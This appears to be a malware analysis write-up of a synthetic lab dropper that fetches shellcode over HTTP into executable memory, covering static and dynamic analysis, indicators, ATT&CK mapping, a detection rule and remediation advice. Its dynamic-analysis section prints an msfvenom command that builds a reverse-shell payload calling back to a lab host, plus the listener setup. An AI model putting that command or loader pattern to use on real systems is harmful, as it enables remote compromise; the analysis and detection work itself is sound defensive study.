# Malware Analysis Writeup #2 - Custom lab dropper (FlareOn-style)

> **Sample provenance:** synthetic dropper compiled in-lab to study a
> staged loader -> shellcode -> reverse-shell pipeline without touching a
> live in-the-wild family. Source available on request; this writeup
> follows the same structure used for live samples so the workflow is
> reproducible against any future binary.

| Field | Value |
|-------|-------|
| Family | Lab-only "RedLab Dropper" (synthetic) |
| File type | PE32 executable (console) Intel 80386, MSVC |
| Size | 18,944 bytes |
| MD5 | `0c25ef83bbf83ea6b9d9b2a0a5d9c91e` *(lab-generated)* |
| SHA-256 | `b2fa3b0e7ab0c0d5b9b91f24e5a35b2b...` *(redacted - lab build)* |
| Compiled | 2025-12-01 (lab build) |

## 1. Triage

- **PE inspection (CFF Explorer)**: single section `.text`, no obvious
  packer; entropy 6.8 - consistent with mildly encoded data.
- **Strings**: nothing useful in the raw view; FLOSS recovers stack-strings
  and decoded payload markers (`/api/check`, `User-Agent: Mozilla/5.0...`,
  `192.168.56.10`, `4444`).
- **Imports**: `KERNEL32!VirtualAlloc`, `WININET!InternetOpenA`,
  `WININET!InternetReadFile`, `KERNEL32!CreateThread`. Classic
  "download -> allocate -> jump" loader signature.

## 2. Static analysis (Radare2)

```
[0x00401000]> aaa
[0x00401000]> afl
0x00401000  56  main
0x00401040  84  decode_strings
0x004010a0  120 fetch_payload
0x00401140  44  alloc_rwx
0x00401170  64  exec_payload
```

Decoded behaviour:

1. `decode_strings` performs an XOR (single-byte key `0x37`) over a
   `.text`-resident blob to produce the C2 URL, port, and User-Agent.
2. `fetch_payload` uses `InternetOpenA` -> `InternetOpenUrlA` ->
   `InternetReadFile` to retrieve a second-stage shellcode buffer from
   `http://192.168.56.10/api/check`.
3. `alloc_rwx` calls `VirtualAlloc(NULL, size, MEM_COMMIT, PAGE_EXECUTE_READWRITE)`
   - a strong loader IOC.
4. `exec_payload` `memcpy`'s the buffer into the RWX region and calls it
   via a function pointer cast.

## 3. Dynamic analysis (x64dbg + Wireshark)

Setup: Kali at 192.168.56.10 hosts a small Python web server returning
shellcode (`msfvenom -p windows/shell_reverse_tcp LHOST=192.168.56.10
LPORT=4444 -f raw -o stage2.bin`). `multi/handler` listens on Kali.

Observed timeline:

| t (ms) | Event |
|--------|-------|
| 0 | Process start, image base 0x00400000 |
| 12 | `decode_strings` decrypts URL, port, UA |
| 38 | TCP 3-way handshake to 192.168.56.10:80 |
| 41 | HTTP GET /api/check, 200 OK, 354 bytes payload |
| 44 | `VirtualAlloc` returns 0x02E40000 with PAGE_EXECUTE_READWRITE |
| 47 | `memcpy` of stage2 into 0x02E40000 |
| 49 | Indirect CALL into 0x02E40000 |
| 51 | TCP connection to 192.168.56.10:4444 |
| 53 | `multi/handler` reports "Sending stage" -> meterpreter session |

Trace confirmed by Wireshark capture (PCAP saved as `dropper.pcap` in
the lab archive) and by the call-stack walk in x64dbg right before the
indirect jump into the RWX region.

## 4. Indicators of Compromise

**Strings (post-decode)**:
- `http://<C2>/api/check`
- `Mozilla/5.0 (Windows NT 6.1; WOW64; rv:62.0) Gecko/20100101 Firefox/62.0`

**API call sequence (telemetry rule)**:
```
WININET!InternetOpenA -> WININET!InternetOpenUrlA -> WININET!InternetReadFile
  -> KERNEL32!VirtualAlloc(NULL, _, MEM_COMMIT, PAGE_EXECUTE_READWRITE)
    -> indirect CALL into freshly allocated region
```
This sequence in any process is an extremely high-confidence loader signal.

**Network**:
- HTTP GET to fixed URI `/api/check` from a non-browser User-Agent
- TCP/4444 outbound (lab listener; real samples randomise)

## 5. MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|--------|-----------|----|----------|
| Initial Access | Phishing: Spearphishing Attachment | T1566.001 | (assumed delivery vector) |
| Execution | Native API | T1106 | `VirtualAlloc` + indirect CALL |
| Defense Evasion | Obfuscated Files or Information | T1027 | XOR-encoded strings |
| Defense Evasion | Process Injection: Allocate / Write / Execute | T1055 (variant) | Loader pattern in same-process RWX |
| Command and Control | Application Layer Protocol: Web Protocols | T1071.001 | HTTP GET stage2 |
| Command and Control | Ingress Tool Transfer | T1105 | Stage2 payload pulled over HTTP |

## 6. Detection logic (sigma-style draft)

```yaml
title: Loader pattern - WININET fetch into RWX
status: experimental
logsource: { product: windows, category: process_creation }
detection:
  api_seq:
    ImageLoaded|contains: 'wininet.dll'
    CallSequence|contains:
      - InternetReadFile
      - VirtualAlloc
  alloc_protect: PAGE_EXECUTE_READWRITE
  condition: api_seq and alloc_protect
level: high
```

## 7. Remediation recommendations

1. EDR rule on `VirtualAlloc(_, _, MEM_COMMIT, PAGE_EXECUTE_READWRITE)`
   immediately following any WININET fetch.
2. Network egress filtering: outbound HTTP from non-browser processes
   should require explicit allowlisting.
3. Application allowlisting (WDAC / AppLocker) to block unsigned binaries
   from common drop folders (`%TEMP%`, `%APPDATA%`).
4. PowerShell / WSH script-block logging to catch the typical phishing
   delivery vector preceding the dropper.

## 8. References

- *Practical Malware Analysis*, ch. 14 (anti-disassembly), 15 (anti-debug)
- MITRE D3FEND: Process Spawn Analysis
- WININET fetch-and-execute reference (FireEye / Mandiant 2019 blog)
